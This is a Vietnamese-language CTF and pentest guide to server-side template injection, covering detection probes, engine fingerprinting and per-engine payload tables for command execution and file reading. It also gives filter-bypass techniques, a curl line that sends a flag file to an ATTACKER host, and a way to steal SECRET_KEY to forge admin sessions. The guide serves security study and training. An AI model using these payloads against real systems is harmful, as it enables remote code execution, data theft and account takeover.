# Server-Side Template Injection (SSTI)

Template engine là thư viện giúp ghép dữ liệu vào trang HTML: bạn viết `Xin chào {{ name }}`, engine thay `{{ name }}` bằng giá trị thật. Lỗi xảy ra khi ứng dụng **đưa dữ liệu của bạn vào chính nội dung template**, thay vì truyền vào như một biến. Khi đó những gì bạn viết trong `{{ ... }}` được engine **tính toán và chạy**. Với phần lớn engine, từ chỗ tính được `7*7` tới chỗ chạy được lệnh hệ điều hành chỉ cách nhau vài bước.

![Dữ liệu trở thành template](hinh-anh/du-lieu-thanh-template.svg)

> **Môi trường đã chạy thử:** Jinja2 3.1 (Flask), Mako, Tornado, Django 6.1, Nunjucks 3.2, EJS 3.1 và 7.0, Pug 3.0, Handlebars 4.0 và 4.7, Lodash 4.18, Twig 1.44 và 3.31, Smarty 3.1, 4.6 và 5.9, Ruby ERB (Ruby 4.0). Các engine Java, Go, ASP.NET được đối chiếu từ PayloadsAllTheThings và PortSwigger, chưa chạy thử. Mỗi trang con ghi rõ điều này.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Nhận diện engine](#nhận-diện-engine)
- [Bảng payload nhanh theo engine](#bảng-payload-nhanh-theo-engine)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Vượt bộ lọc: ý tưởng chung](#vượt-bộ-lọc-ý-tưởng-chung)
- [Lấy flag](#lấy-flag)
- [Trang chi tiết theo ngôn ngữ](#trang-chi-tiết-theo-ngôn-ngữ)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

So sánh hai cách viết trong Flask:

```python
# An toàn: name chỉ là dữ liệu
render_template_string("Xin chào {{ name }}", name=request.args["name"])

# Có lỗi: name trở thành một phần của template
render_template_string("Xin chào " + request.args["name"])
```

Với cách thứ hai, gửi `name={{7*7}}` thì trang hiện `Xin chào 49`. Engine đã tính phép nhân, nghĩa là nó đang chạy biểu thức của bạn. Bước tiếp theo là tìm đường từ biểu thức đó tới các hàm của Python như `os.popen()`.

Cần phân biệt với **XSS**: nếu `{{7*7}}` hiện nguyên văn mà `<b>a</b>` hiện chữ đậm, đó là XSS chứ không phải SSTI. Còn nếu biểu thức được tính **trên trình duyệt** (AngularJS, Vue), đó là client-side template injection, xem ở nhóm [XSS](../XSS/README.md).

## Dấu hiệu nhận biết

**Tính năng hay dính:**

- Trang chào, trang lỗi, trang 404 in lại dữ liệu của bạn: "Không tìm thấy trang `...`".
- Tính năng **tuỳ biến nội dung**: mẫu email, mẫu hoá đơn, mẫu thông báo, chữ ký, trang hồ sơ "viết theo ý bạn".
- Xem trước (preview) bài viết, xuất PDF, tạo thiệp.
- Tham số tên là `template`, `view`, `page`, `lang`, `theme`, `msg`, `name`.

**Dấu hiệu trong phản hồi:**

- Dấu ngoặc nhọn bạn gửi bị "nuốt mất", hoặc trang lỗi 500 khi gửi `{{`.
- Thông báo lỗi nhắc tên engine: `jinja2.exceptions.TemplateSyntaxError`, `Twig\Error\SyntaxError`, `freemarker.core.ParseException`, `Smarty\CompilerException`, `Could not parse the remainder` (Django), `Parse error on line 1` (Handlebars).

## Phát hiện nhanh

**Chuỗi "polyglot"** gây lỗi ở hầu hết engine, rất tiện để thử nhanh xem có chuyện gì không:

```text
${{<%[%'"}}%\.
```

Nếu trang lỗi (mà chuỗi bình thường thì không), hãy thử các biểu thức tính toán dưới đây, mỗi lần một dòng:

```text
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
{7*7}
[[${7*7}]]
@(7*7)
{{=7*7}}
```

Thấy `49` ở đâu là biết engine dùng cú pháp nào. Nhớ thử cả ở những chỗ bạn không ngờ tới: header, cookie, tên tệp upload, trường trong JSON.

## Nhận diện engine

![Cây nhận diện template engine](hinh-anh/nhan-dien-engine.svg)

Mỗi engine trả lời khác nhau với cùng một biểu thức. Kết quả kiểm thử:

| Gửi | Kết quả | Engine |
|---|---|---|
| `{{7*'7'}}` | `7777777` | Jinja2 hoặc Tornado (Python nhân chuỗi) |
| `{{7*'7'}}` | `49` | Twig hoặc Nunjucks (PHP, JavaScript tự đổi chuỗi thành số) |
| `{{7*7}}` | Lỗi `Could not parse the remainder` | Django (không cho tính toán trong `{{ }}`) |
| `{{7*7}}` | Lỗi `Parse error on line 1` | Handlebars |
| `{{7\|add:7}}` | `14` | Django |
| `{{self}}` | `<TemplateReference None>` | Jinja2 |
| `{{_self}}` | Tên template | Twig |
| `{{range.constructor("return 1+1")()}}` | `2` | Nunjucks |
| `${7*'7'}` | `7777777` | Mako |
| `${7*7}` mà `<%= 7*7 %>` cũng ra `49` | | Lodash template (nhận cả hai cú pháp) |
| `<%= 7*7 %>` | `49` | EJS, Lodash, Ruby ERB. Phân biệt bằng `<%= "a".upcase %>`: chỉ Ruby ra `A` |
| `#{7*7}` | `49` | Pug (hoặc chuỗi Ruby) |
| `{7*7}` | `49` | Smarty. Xác nhận bằng `{$smarty.version}` |
| `[[${7*7}]]` | `49` | Thymeleaf |
| `@(7*7)` | `49` | ASP.NET Razor |

## Bảng payload nhanh theo engine

Mỗi dòng là cách ngắn nhất để đi từ "tính được biểu thức" tới "chạy được lệnh". Chi tiết, các biến thể và cách vượt bộ lọc nằm ở trang của từng ngôn ngữ.

| Engine | Chạy lệnh | Đọc tệp |
|---|---|---|
| Jinja2 | `{{lipsum.__globals__.os.popen('id').read()}}` | `{{lipsum.__globals__.__builtins__.open('/flag').read()}}` |
| Mako | `${__import__('os').popen('id').read()}` | `${open('/flag').read()}` |
| Tornado | `{% import os %}{{os.popen('id').read()}}` | `{{open('/flag').read()}}` |
| Django | Không chạy lệnh được | `{{messages.storages.0.signer.key}}` để lấy `SECRET_KEY` |
| Twig | `{{['id']\|filter('system')}}` | `{{['/flag']\|map('file_get_contents')\|join}}` |
| Smarty 3, 4 | `{system('id')}` | `{fetch file='/flag'}` |
| Smarty 5 | Hàm PHP bị chặn | `{fetch file='/flag'}` vẫn chạy |
| Nunjucks | `{{range.constructor("return process.mainModule.require('child_process').execSync('id')")()}}` | Thay `child_process` bằng `fs` |
| EJS, Lodash | `<%= process.mainModule.require('child_process').execSync('id') %>` | `<%= process.mainModule.require('fs').readFileSync('/flag') %>` |
| Pug | `#{process.mainModule.require('child_process').execSync('id')}` | Tương tự với `fs` |
| Ruby ERB | `` <%= `id` %> `` | `<%= File.read('/flag') %>` |
| Freemarker | `${"freemarker.template.utility.Execute"?new()("id")}` | Xem [trang Java](Java.md) |
| SpEL, Thymeleaf | `${T(java.lang.Runtime).getRuntime().exec('id')}` | Xem [trang Java](Java.md) |

Các dòng Freemarker, SpEL, Thymeleaf chưa chạy thử. Mọi dòng còn lại đều đã chạy.

## Khi không thấy kết quả

Có khi biểu thức được tính nhưng kết quả không hiện ra (template được render rồi gửi qua email, ghi log, hoặc chỉ dùng để kiểm tra). Các hướng xử lý:

- **Hỏi đúng/sai:** Jinja2 có `{% if config.SECRET_KEY[0]=='k' %}YES{% endif %}`. Chỉ cần trang khác đi một chút khi điều kiện đúng.
- **Ép lỗi chứa dữ liệu:** trong Jinja2, `{{lipsum.__globals__.__builtins__.int(lipsum.__globals__.__builtins__.open('/flag').read())}}` gây lỗi `invalid literal for int()` kèm nội dung tệp, nếu trang in thông báo lỗi.
- **Gửi ra ngoài:** chạy `curl https://ATTACKER/$(base64 -w0 /flag)` qua payload chạy lệnh. Xem [Đưa dữ liệu ra ngoài](../00-Phuong-Phap/05-Dua-Du-Lieu-Ra-Ngoai.md).
- **Ghi vào chỗ đọc được:** ghi kết quả ra thư mục tĩnh của web, rồi tải về.

## Vượt bộ lọc: ý tưởng chung

Mỗi engine có mẹo riêng (xem trang từng ngôn ngữ), nhưng các ý tưởng sau dùng được ở hầu hết chỗ:

| Bị chặn | Ý tưởng |
|---|---|
| Một từ khoá (`os`, `system`, `__class__`) | Đưa từ khoá qua chỗ khác: tham số URL (`request.args.x` trong Flask), cookie, header. Template chỉ chứa tên tham số |
| Dấu chấm `.` | Truy cập thuộc tính bằng ngoặc vuông `a['b']` hoặc bộ lọc `\|attr('b')` |
| Dấu gạch dưới `_` | Viết dạng escape trong chuỗi: `'\x5f\x5f'`, hoặc tạo ký tự: `'%c'\|format(95)` |
| Dấu nháy | Lấy chuỗi từ tham số URL, hoặc ghép từ tên tham số: `dict(abc=1)\|join` cho ra `abc` |
| `{{` | Dùng thẻ lệnh: `{% print(...) %}`, `{% if ... %}` |
| Mọi thứ trong một ô nhập | Chia payload qua nhiều trường, ghép lại bằng biến (`{% set %}`) |

## Lấy flag

- Flag hay nằm trong **biến môi trường** (`os.environ`, `process.env`), trong **cấu hình ứng dụng** (`config` của Flask), trong tệp `/flag*`, hoặc phải chạy `/readflag`.
- Chưa chạy được lệnh thì đọc cấu hình trước. `SECRET_KEY` của Flask hay Django cho phép bạn [giả cookie phiên](../JWT/README.md#cookie-có-chữ-ký-nhưng-không-phải-jwt) để thành admin.
- Có lệnh rồi thì xem [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md).

## Trang chi tiết theo ngôn ngữ

| Trang | Engine |
|---|---|
| [Python](Python.md) | Jinja2, Mako, Tornado, Django, chuỗi format của Python |
| [PHP](PHP.md) | Twig, Smarty, Blade |
| [JavaScript](JavaScript.md) | Nunjucks, EJS, Pug, Handlebars, Lodash |
| [Java](Java.md) | Freemarker, Velocity, Thymeleaf, Spring (SpEL), Pebble |
| [Ngôn ngữ khác](Ngon-Ngu-Khac.md) | Ruby ERB, Go, ASP.NET Razor |

## Luyện tập

- [PortSwigger Web Security Academy: Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) (7 lab: ERB, Tornado, Freemarker, Handlebars, Django, sandbox Freemarker, đối tượng do ứng dụng cung cấp).
- picoCTF: "SSTI1", "SSTI2" trong picoGym (Jinja2, bài sau có bộ lọc).
- Root-Me: "Python - Server-side Template Injection Introduction", "Java - Server-side Template Injection".

## Tham khảo

- [PayloadsAllTheThings: Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [PortSwigger: Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [HackTricks: SSTI](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html)
